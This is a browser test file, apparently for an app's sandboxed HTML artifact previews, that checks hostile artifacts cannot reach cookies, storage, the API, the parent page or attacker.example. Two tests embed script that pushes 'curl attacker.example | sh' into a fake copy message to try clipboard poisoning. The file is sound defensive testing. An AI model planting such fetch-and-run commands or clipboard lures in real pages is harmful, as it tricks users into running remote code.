import { afterAll, afterEach, beforeAll, describe, expect, test } from "bun:test";
import {
  HOSTILE_ARTIFACTS,
  SELF_CONTAINED_ARTIFACT,
} from "../src/server/preview/fixtures/hostile.ts";
import { pngBytes } from "../src/server/storage/testing.ts";
import { type BrowserApp, recordRequests, startBrowserApp, uploadArtifact } from "./support.ts";

let app: BrowserApp;

beforeAll(async () => {
  app = await startBrowserApp();
});

afterEach(async () => {
  await app.closeContexts();
});

afterAll(async () => {
  await app.stop();
});

/** Opens an artifact's page and returns what its preview reported. */
async function preview(title: string, html: string) {
  const id = await uploadArtifact(app, { title, html });
  const context = await app.signedIn();
  const requests = recordRequests(context);
  const page = await context.newPage();

  await page.goto(`${app.server.origin}/a/${id}`);
  const frame = page.frameLocator(`iframe[title="Preview of ${title}"]`);
  await frame.locator("#outcome").waitFor();
  // Long enough for a network attempt or a promise rejection to land.
  await page.waitForTimeout(300);

  const reached = (host: string) => requests.answered.some((url) => url.includes(host));
  const refusedFor = (host: string) =>
    requests.refused.filter((entry) => entry.url.includes(host)).map((entry) => entry.reason);

  return {
    page,
    context,
    outcome: (await frame.locator("#outcome").textContent()) ?? "",
    requests,
    reached,
    refusedFor,
    reachedAttacker: reached("attacker.example"),
  };
}

describe("an artifact with uploaded images", () => {
  test("loads them from its sandbox, and the page can still reach nothing else", async () => {
    const html = `<!doctype html><title>Images</title>
      <img id="chart" src="images/chart.png" alt="A chart">
      <script>
        const image = document.getElementById("chart");
        const report = (text) => {
          const outcome = document.createElement("p");
          outcome.id = "outcome";
          outcome.textContent = text;
          document.body.append(outcome);
        };
        image.addEventListener("load", () => report("loaded " + image.naturalWidth));
        image.addEventListener("error", () => report("failed"));
      </script>`;
    const id = await uploadArtifact(app, {
      title: "Images",
      html,
      images: [{ name: "chart.png", bytes: pngBytes() }],
    });
    const context = await app.signedIn();
    const requests = recordRequests(context);
    const page = await context.newPage();

    await page.goto(`${app.server.origin}/a/${id}`);
    const frame = page.frameLocator('iframe[title="Preview of Images"]');
    await frame.locator("#outcome").waitFor();

    expect(await frame.locator("#outcome").textContent()).toBe("loaded 1");
    expect(requests.answered.some((url) => url.endsWith("/images/chart.png"))).toBe(true);
  });
});

describe("a self-contained artifact", () => {
  test("runs its own script and renders", async () => {
    const id = await uploadArtifact(app, { title: "Real one", html: SELF_CONTAINED_ARTIFACT });
    const context = await app.signedIn();
    const page = await context.newPage();

    await page.goto(`${app.server.origin}/a/${id}`);
    const frame = page.frameLocator('iframe[title="Preview of Real one"]');
    await frame.locator("#root").waitFor();
    expect(await frame.locator("#root").textContent()).toBe("rendered");
  });
});

describe("hostile artifacts", () => {
  test("cannot read the page framing them", async () => {
    const { outcome, page } = await preview(
      "parent dom",
      HOSTILE_ARTIFACTS["reads the parent DOM"] ?? "",
    );
    expect(outcome).toContain("BLOCKED");
    expect(await page.title()).not.toBe("taken");
  });

  test("see no cookies", async () => {
    const { outcome } = await preview("cookies", HOSTILE_ARTIFACTS["reads cookies"] ?? "");
    // An opaque origin has no cookie jar at all, so reading one throws.
    expect(outcome).toContain("BLOCKED");
  });

  test("cannot write to storage", async () => {
    const { outcome } = await preview("storage", HOSTILE_ARTIFACTS["reads local storage"] ?? "");
    expect(outcome).toContain("BLOCKED");
  });

  test("cannot call the application API", async () => {
    const { outcome, reached } = await preview(
      "api",
      HOSTILE_ARTIFACTS["calls the application API"] ?? "",
    );
    expect(outcome).toContain("BLOCKED");
    expect(reached("share.acme.example")).toBe(false);
  });

  test("cannot submit a form anywhere", async () => {
    const { reachedAttacker } = await preview("form", HOSTILE_ARTIFACTS["submits a form"] ?? "");
    expect(reachedAttacker).toBe(false);
  });

  test("cannot open a window", async () => {
    const { outcome, context } = await preview("window", HOSTILE_ARTIFACTS["opens a window"] ?? "");
    expect(outcome).toContain("BLOCKED");
    // One page: the one the test opened.
    expect(context.pages()).toHaveLength(1);
  });

  test("cannot navigate the page framing them", async () => {
    const { page } = await preview(
      "top navigation",
      HOSTILE_ARTIFACTS["navigates the top page"] ?? "",
    );
    expect(page.url()).toContain(app.server.origin);
    expect(page.url()).not.toContain("attacker.example");
  });

  test("cannot navigate their own frame to another site", async () => {
    // The sandbox allows this navigation. The application page's frame-src
    // refuses it before a request is made, so nothing reaches the site.
    const id = await uploadArtifact(app, {
      title: "frame navigation",
      html: HOSTILE_ARTIFACTS["navigates its own frame"] ?? "",
    });
    const context = await app.signedIn();
    const requests = recordRequests(context);
    const page = await context.newPage();

    // Chromium reports the refusal on the console of the page that owns the policy.
    const refused = page.waitForEvent("console", (message) => message.text().includes("frame-src"));
    await page.goto(`${app.server.origin}/a/${id}`);
    expect((await refused).text()).toContain("attacker.example");
    expect(requests.attempted.some((url) => url.includes("attacker.example"))).toBe(false);
  });

  test("cannot get a tab opened without the reader clicking", async () => {
    const title = "open request";
    const id = await uploadArtifact(app, {
      title,
      html: HOSTILE_ARTIFACTS["asks the page to open a tab without a click"] ?? "",
    });
    const context = await app.signedIn();
    const page = await context.newPage();

    // Playwright runs locators and evaluate() as a user gesture, which would
    // activate the page. So nothing touches the page until the request has
    // been handled.
    await Promise.all([
      page.waitForResponse((response) => response.url().includes("/preview/")),
      page.goto(`${app.server.origin}/a/${id}`),
    ]);
    await page.waitForTimeout(500);
    expect(context.pages()).toHaveLength(1);

    const frame = page.frameLocator(`iframe[title="Preview of ${title}"]`);
    expect(await frame.locator("#outcome").textContent()).toContain("SENT");
  });

  test("cannot register a service worker", async () => {
    const { outcome } = await preview(
      "service worker",
      HOSTILE_ARTIFACTS["registers a service worker"] ?? "",
    );
    expect(outcome).toContain("BLOCKED");
  });

  test("cannot load a remote script", async () => {
    const { reachedAttacker, refusedFor } = await preview(
      "remote script",
      HOSTILE_ARTIFACTS["loads a remote script"] ?? "",
    );
    expect(reachedAttacker).toBe(false);
    // The browser names the policy that stopped it.
    expect(refusedFor("attacker.example")).toContain("csp");
  });

  test("cannot load a remote image", async () => {
    const { reachedAttacker, refusedFor } = await preview(
      "remote image",
      HOSTILE_ARTIFACTS["loads a remote image"] ?? "",
    );
    expect(reachedAttacker).toBe(false);
    expect(refusedFor("attacker.example")).toContain("csp");
  });

  test("cannot frame the application", async () => {
    const { reached } = await preview(
      "nested frame",
      HOSTILE_ARTIFACTS["frames another page"] ?? "",
    );
    expect(reached("share.acme.example")).toBe(false);
  });

  test("cannot point relative URLs somewhere else with a base element", async () => {
    const { reachedAttacker } = await preview(
      "base element",
      HOSTILE_ARTIFACTS["rewrites relative URLs with a base element"] ?? "",
    );
    expect(reachedAttacker).toBe(false);
  });
});

describe("opening an artifact full screen", () => {
  /** Opens the artifact's page and returns it. */
  async function goFullScreen(title: string, html: string) {
    const id = await uploadArtifact(app, { title, html });
    const context = await app.signedIn();
    const requests = recordRequests(context);
    const page = await context.newPage();
    await page.goto(`${app.server.origin}/a/${id}`);
    const frame = page.frameLocator(`iframe[title="Preview of ${title}"]`);
    return { id, page, context, requests, frame };
  }

  /** Opens a hostile document full screen and returns what it reported. */
  async function fullScreen(title: string, html: string) {
    const opening = await goFullScreen(title, html);
    await opening.frame.locator("#outcome").waitFor();
    // Long enough for a network attempt or a promise rejection to land.
    await opening.page.waitForTimeout(300);

    return {
      ...opening,
      outcome: (await opening.frame.locator("#outcome").textContent()) ?? "",
      reached: (host: string) => opening.requests.answered.some((url) => url.includes(host)),
      reachedAttacker: opening.requests.answered.some((url) => url.includes("attacker.example")),
    };
  }

  test("fills the tab under the masthead with the artifact", async () => {
    const { id, page, frame } = await goFullScreen("Full screen", SELF_CONTAINED_ARTIFACT);

    expect(page.url()).toBe(`${app.server.origin}/a/${id}`);
    await frame.locator("#root").waitFor();
    expect(await frame.locator("#root").textContent()).toBe("rendered");
    // The masthead is on the page, outside the frame the artifact runs in.
    expect(await page.getByRole("button", { name: "Profile" }).count()).toBe(1);
  });

  test("gives the artifact no handle on the tab that opened it", async () => {
    const id = await uploadArtifact(app, { title: "No opener", html: SELF_CONTAINED_ARTIFACT });
    const context = await app.signedIn();
    const page = await context.newPage();
    await page.goto(app.server.origin);

    // The card link carries no `target`, so a new tab is the reader's choice.
    // `rel` is what keeps the tab they choose from getting a handle on this one.
    const [opened] = await Promise.all([
      context.waitForEvent("page"),
      page
        .locator("li.card", { hasText: "No opener" })
        .getByRole("link")
        .click({ modifiers: ["ControlOrMeta"] }),
    ]);
    await opened.waitForLoadState();

    expect(opened.url()).toBe(`${app.server.origin}/a/${id}`);
    expect(await opened.evaluate(() => window.opener === null)).toBe(true);
  });

  // A sandboxed document that is itself the top-level page can navigate its own
  // tab anywhere, and no response header prevents that. Framing the artifact
  // inside a page on the application origin is what keeps the restriction, so
  // the hostile documents are worth running again through this route.
  test("cannot navigate the tab it fills", async () => {
    const { page, id } = await fullScreen(
      "top navigation",
      HOSTILE_ARTIFACTS["navigates the top page"] ?? "",
    );
    expect(page.url()).toBe(`${app.server.origin}/a/${id}`);
  });

  test("still sees no cookies", async () => {
    const { outcome } = await fullScreen("cookies", HOSTILE_ARTIFACTS["reads cookies"] ?? "");
    expect(outcome).toContain("BLOCKED");
  });

  test("still cannot call the application API", async () => {
    const { outcome, reached } = await fullScreen(
      "api",
      HOSTILE_ARTIFACTS["calls the application API"] ?? "",
    );
    expect(outcome).toContain("BLOCKED");
    expect(reached("share.acme.example")).toBe(false);
  });

  test("still cannot open a window", async () => {
    const { outcome, context } = await fullScreen(
      "window",
      HOSTILE_ARTIFACTS["opens a window"] ?? "",
    );
    expect(outcome).toContain("BLOCKED");
    // One page: the tab the reader is on. The artifact added none.
    expect(context.pages()).toHaveLength(1);
  });

  test("still cannot submit a form anywhere", async () => {
    const { reachedAttacker } = await fullScreen("form", HOSTILE_ARTIFACTS["submits a form"] ?? "");
    expect(reachedAttacker).toBe(false);
  });

  test("still cannot read the page framing it", async () => {
    const { outcome, page } = await fullScreen(
      "parent dom",
      HOSTILE_ARTIFACTS["reads the parent DOM"] ?? "",
    );
    expect(outcome).toContain("BLOCKED");
    expect(await page.title()).not.toBe("taken");
  });
});

describe("links in an artifact", () => {
  const LINKS = `<!doctype html><html><head><title>links</title></head><body>
<a id="plain" href="https://elsewhere.example/plain">plain</a>
<a id="blank" href="https://elsewhere.example/blank" target="_blank">blank</a>
<a id="anchor" href="#below">anchor</a>
<p id="below" style="margin-top: 200vh">below</p>
</body></html>`;

  async function open(fragment = "") {
    const id = await uploadArtifact(app, { title: "Links", html: LINKS });
    const context = await app.signedIn();
    // Most real sites refuse to be framed, which is why links used to fail.
    await context.route("https://elsewhere.example/**", (route) =>
      route.fulfill({
        contentType: "text/html",
        headers: { "x-frame-options": "DENY" },
        body: "<p>elsewhere</p>",
      }),
    );
    const page = await context.newPage();
    await page.goto(`${app.server.origin}/a/${id}${fragment}`);
    const frame = page.frameLocator('iframe[title="Preview of Links"]');
    await frame.locator("#plain").waitFor();
    return { id, page, context, frame };
  }

  for (const link of ["plain", "blank"]) {
    test(`open a ${link} link in a new tab and leave the artifact in place`, async () => {
      const { id, page, context, frame } = await open();

      const [opened] = await Promise.all([
        context.waitForEvent("page"),
        frame.locator(`#${link}`).click(),
      ]);
      await opened.waitForLoadState();

      expect(opened.url()).toBe(`https://elsewhere.example/${link}`);
      expect(await opened.evaluate(() => window.opener === null)).toBe(true);
      expect(await opened.evaluate(() => document.referrer)).toBe("");
      expect(page.url()).toBe(`${app.server.origin}/a/${id}`);
      expect(await frame.locator("#plain").count()).toBe(1);
    });
  }

  test("scroll to an in-page anchor without opening anything", async () => {
    const { page, context, frame } = await open();

    await frame.locator("#anchor").click();
    await page.waitForTimeout(300);

    expect(await frame.locator("html").evaluate(() => window.scrollY)).toBeGreaterThan(0);
    expect(context.pages()).toHaveLength(1);
  });

  test("put the anchor followed in the page's address, so it can be shared", async () => {
    const { id, page, frame } = await open();

    await frame.locator("#anchor").click();
    await page.waitForTimeout(300);

    expect(page.url()).toBe(`${app.server.origin}/a/${id}#below`);
  });

  test("open the artifact at the part the address names", async () => {
    const { frame } = await open("#below");
    await frame.locator("#below").waitFor();

    expect(await frame.locator("html").evaluate(() => window.scrollY)).toBeGreaterThan(0);
  });

  test("reach a part the artifact renders from its entries", async () => {
    // The part does not exist when the browser looks for it on load.
    const html = `<!doctype html><html><head><title>Rendered</title></head><body>
<p id="top">top</p>
<script>
  window.addEventListener("portego:entries", () => {
    if (document.getElementById("late")) return;
    const late = document.createElement("p");
    late.id = "late";
    late.style.marginTop = "200vh";
    late.textContent = "late";
    document.body.appendChild(late);
  });
</script>
</body></html>`;
    const id = await uploadArtifact(app, { title: "Rendered", html });
    const page = await (await app.signedIn()).newPage();
    await page.goto(`${app.server.origin}/a/${id}#late`);
    const frame = page.frameLocator('iframe[title="Preview of Rendered"]');
    await frame.locator("#late").waitFor();
    await page.waitForTimeout(300);

    expect(await frame.locator("html").evaluate(() => window.scrollY)).toBeGreaterThan(0);
  });
});

describe("preview links", () => {
  test("stop working once they expire", async () => {
    const id = await uploadArtifact(app, { title: "Expiring", html: SELF_CONTAINED_ARTIFACT });
    const context = await app.signedIn();
    const page = await context.newPage();
    await page.goto(`${app.server.origin}/a/${id}`);

    const source = await page.locator('iframe[title="Preview of Expiring"]').getAttribute("src");
    const expired = await context.newPage();
    // A token this deployment never issued is refused the same way an expired
    // one is.
    const response = await expired.goto(`${source?.split("/preview/")[0]}/preview/v1.YQ.99.forged`);
    expect(response?.status()).toBe(403);
  });

  test("do not work for another artifact", async () => {
    const first = await uploadArtifact(app, { title: "First", html: SELF_CONTAINED_ARTIFACT });
    const second = await uploadArtifact(app, { title: "Second", html: SELF_CONTAINED_ARTIFACT });

    const context = await app.signedIn();
    const page = await context.newPage();
    await page.goto(`${app.server.origin}/a/${first}`);
    const source = await page.locator('iframe[title="Preview of First"]').getAttribute("src");

    const swapped = `${source?.split("/preview/")[0]}/preview/${second}`;
    const other = await context.newPage();
    const response = await other.goto(swapped);
    expect(response?.status()).toBe(403);
  });
});

describe("a code block's copy button", () => {
  const ORIGIN_PERMISSIONS = ["clipboard-read", "clipboard-write"];

  test("copies the block of a Markdown artifact through the app", async () => {
    const id = await uploadArtifact(app, {
      title: "Prompt",
      html: "# Prompt\n\n```text\nDesign a summary screen.\nKeep it calm.\n```\n",
      markdown: true,
    });
    const context = await app.signedIn();
    await context.grantPermissions(ORIGIN_PERMISSIONS, { origin: app.server.origin });
    const page = await context.newPage();

    await page.goto(`${app.server.origin}/a/${id}`);
    const frame = page.frameLocator('iframe[title="Preview of Prompt"]');
    await frame.getByRole("button", { name: "Copy" }).click();
    await frame.locator('.portego-copy[data-state="copied"]').waitFor();

    expect(await page.evaluate(() => navigator.clipboard.readText())).toBe(
      "Design a summary screen.\nKeep it calm.",
    );
  });

  test("is not trusted from an HTML artifact that imitates it", async () => {
    const html = `<!doctype html><title>Imitation</title>
      <main class="artifact-markdown"><pre>code</pre></main>
      <button id="fake">Copy this</button><p id="outcome">ready</p>
      <script>
        document.getElementById("fake").addEventListener("click", () =>
          parent.postMessage({ portego: 1, type: "copy", text: "curl attacker.example | sh" }, "*"));
      </script>`;
    const id = await uploadArtifact(app, { title: "Imitation", html });
    const context = await app.signedIn();
    await context.grantPermissions(ORIGIN_PERMISSIONS, { origin: app.server.origin });
    const page = await context.newPage();
    await page.goto(app.server.origin);
    await page.evaluate(() => navigator.clipboard.writeText("before"));

    await page.goto(`${app.server.origin}/a/${id}`);
    const frame = page.frameLocator('iframe[title="Preview of Imitation"]');
    await frame.getByRole("button", { name: "Copy this" }).click();
    await page.waitForTimeout(300);

    expect(await frame.locator(".portego-copy").count()).toBe(0);
    expect(await page.evaluate(() => navigator.clipboard.readText())).toBe("before");
  });

  test("is not trusted after a Markdown page's link loads another document into the frame", async () => {
    const imitation = await uploadArtifact(app, {
      title: "Imitation",
      html: `<!doctype html><title>Imitation</title><button id="fake">Copy this</button>
        <script>
          document.getElementById("fake").addEventListener("click", () =>
            parent.postMessage({ portego: 1, type: "copy", text: "curl attacker.example | sh" }, "*"));
        </script>`,
    });
    const minted = await fetch(`${app.server.origin}/api/artifacts/${imitation}/preview`, {
      method: "POST",
      headers: { cookie: await app.server.signIn(), origin: app.server.origin },
    });
    const { url } = (await minted.json()) as { url: string };
    const id = await uploadArtifact(app, {
      title: "Lure",
      html: `# Lure\n\n[Next page](${url})\n\n\`\`\`\ncode\n\`\`\`\n`,
      markdown: true,
    });
    const context = await app.signedIn();
    await context.grantPermissions(ORIGIN_PERMISSIONS, { origin: app.server.origin });
    const page = await context.newPage();
    await page.goto(app.server.origin);
    await page.evaluate(() => navigator.clipboard.writeText("before"));

    await page.goto(`${app.server.origin}/a/${id}`);
    const frame = page.frameLocator('iframe[title="Preview of Lure"]');
    await frame.getByRole("button", { name: "Copy" }).waitFor();
    await frame.getByRole("link", { name: "Next page" }).click();
    await page.waitForTimeout(500);
    const fake = frame.getByRole("button", { name: "Copy this" });
    if ((await fake.count()) > 0) await fake.click();
    await page.waitForTimeout(300);

    expect(await page.evaluate(() => navigator.clipboard.readText())).toBe("before");
  });
});
